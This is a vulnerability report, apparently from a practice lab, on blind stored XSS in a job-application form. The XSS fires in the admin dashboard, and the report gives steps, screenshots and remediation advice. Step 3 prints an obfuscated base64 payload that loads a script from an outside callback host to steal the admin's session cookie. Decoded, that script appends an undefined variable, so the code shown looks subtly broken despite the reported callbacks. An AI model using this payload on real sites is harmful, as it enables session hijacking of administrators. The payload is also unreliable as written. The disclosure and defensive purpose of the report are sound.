## Title
Blind XSS - HireFlow Careers
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://hireflow.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
A blind cross-site scripting (XSS) vulnerability exists in the job application workflow at `https://hireflow.pwnedbox.site/apply.php?job=1`. A malicious application triggers JavaScript when it appears in the recent applications list at `https://hireflow.pwnedbox.site/admin/index.php`.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1. Visit `https://hireflow.pwnedbox.site/`, select **Explore open roles**, and open the **Senior Product Designer** role.
2. Click **Apply for this role**.
3. Enter the following payload in the applicant name fields and **Cover letter**:

   ```html
   "><img src=x id=dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgic2NyaXB0Iik7YS5zcmM9Imh0dHBzOi8veHNzLnJlcG9ydC9jL3NhdHlhYnJhdGFiZWhlcmE2MDE2NSI7ZG9jdW1lbnQuYm9keS5hcHBlbmRDaGlsZChoKTs&#61; onerror=eval(atob(this.id))>
   ```

4. Complete the remaining required fields, attach a resume, and submit the application.
5. Sign in at `https://hireflow.pwnedbox.site/admin/login.php` and open the admin dashboard.
6. Check the XSS reporting dashboard for callbacks from `https://hireflow.pwnedbox.site/admin/index.php`. The callback details include the JavaScript-readable `PHPSESSID` cookie.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
1. HireFlow homepage with the open roles link.

<img width="1920" height="971" alt="1" src="https://github.com/user-attachments/assets/1d90f475-c62c-46c3-a683-e2516d65a94a" />

2. Open roles page showing the Senior Product Designer position.

<img width="1920" height="971" alt="2" src="https://github.com/user-attachments/assets/cdda4afb-74e3-487d-bfe9-8fd913b18c2b" />

3. Job details page with the application button.

<img width="1920" height="967" alt="3" src="https://github.com/user-attachments/assets/8b387070-94e7-4a70-b89d-bd16c01ca878" />

4. Application form showing the payload in the cover letter.

<img width="1920" height="967" alt="4" src="https://github.com/user-attachments/assets/0c1629cd-f935-4c9c-9913-4ae9feb4140b" />

5. Application submission confirmation and reference number.

<img width="1920" height="966" alt="5" src="https://github.com/user-attachments/assets/2214710e-9a68-4438-8c17-eec6d040eb6f" />

6. Application status page displaying the submitted applicant information.

<img width="1920" height="968" alt="6" src="https://github.com/user-attachments/assets/c5498109-4c5d-4a83-9593-581a21e293e2" />

7. Admin sign-in page.

<img width="1920" height="966" alt="7" src="https://github.com/user-attachments/assets/cb5fc0a0-28a0-43d6-b00d-8ba0d7685248" />

8. Admin dashboard showing the submitted application.

<img width="1920" height="972" alt="8" src="https://github.com/user-attachments/assets/50a21624-58c6-4fae-8a52-23b72c77d263" />

9. XSS reporting dashboard showing callbacks from the admin dashboard.

<img width="1920" height="967" alt="9" src="https://github.com/user-attachments/assets/8b8fdb99-dd37-41dd-a09b-5fc32582582e" />

10. Callback details showing the affected URL and captured session cookie.

<img width="1920" height="968" alt="10" src="https://github.com/user-attachments/assets/711d1b05-6b87-4a79-a912-3406bccf7225" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
An attacker can execute JavaScript in an administrator's browser when the application appears on the dashboard. The script can access and transmit the JavaScript-readable session cookie.
## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1. Apply context-aware output encoding to application data in admin views.
2. Render untrusted input as text rather than HTML.
3. Set session cookies with `HttpOnly`, `Secure`, and an appropriate `SameSite` attribute.
4. Implement a restrictive Content Security Policy to limit script execution.
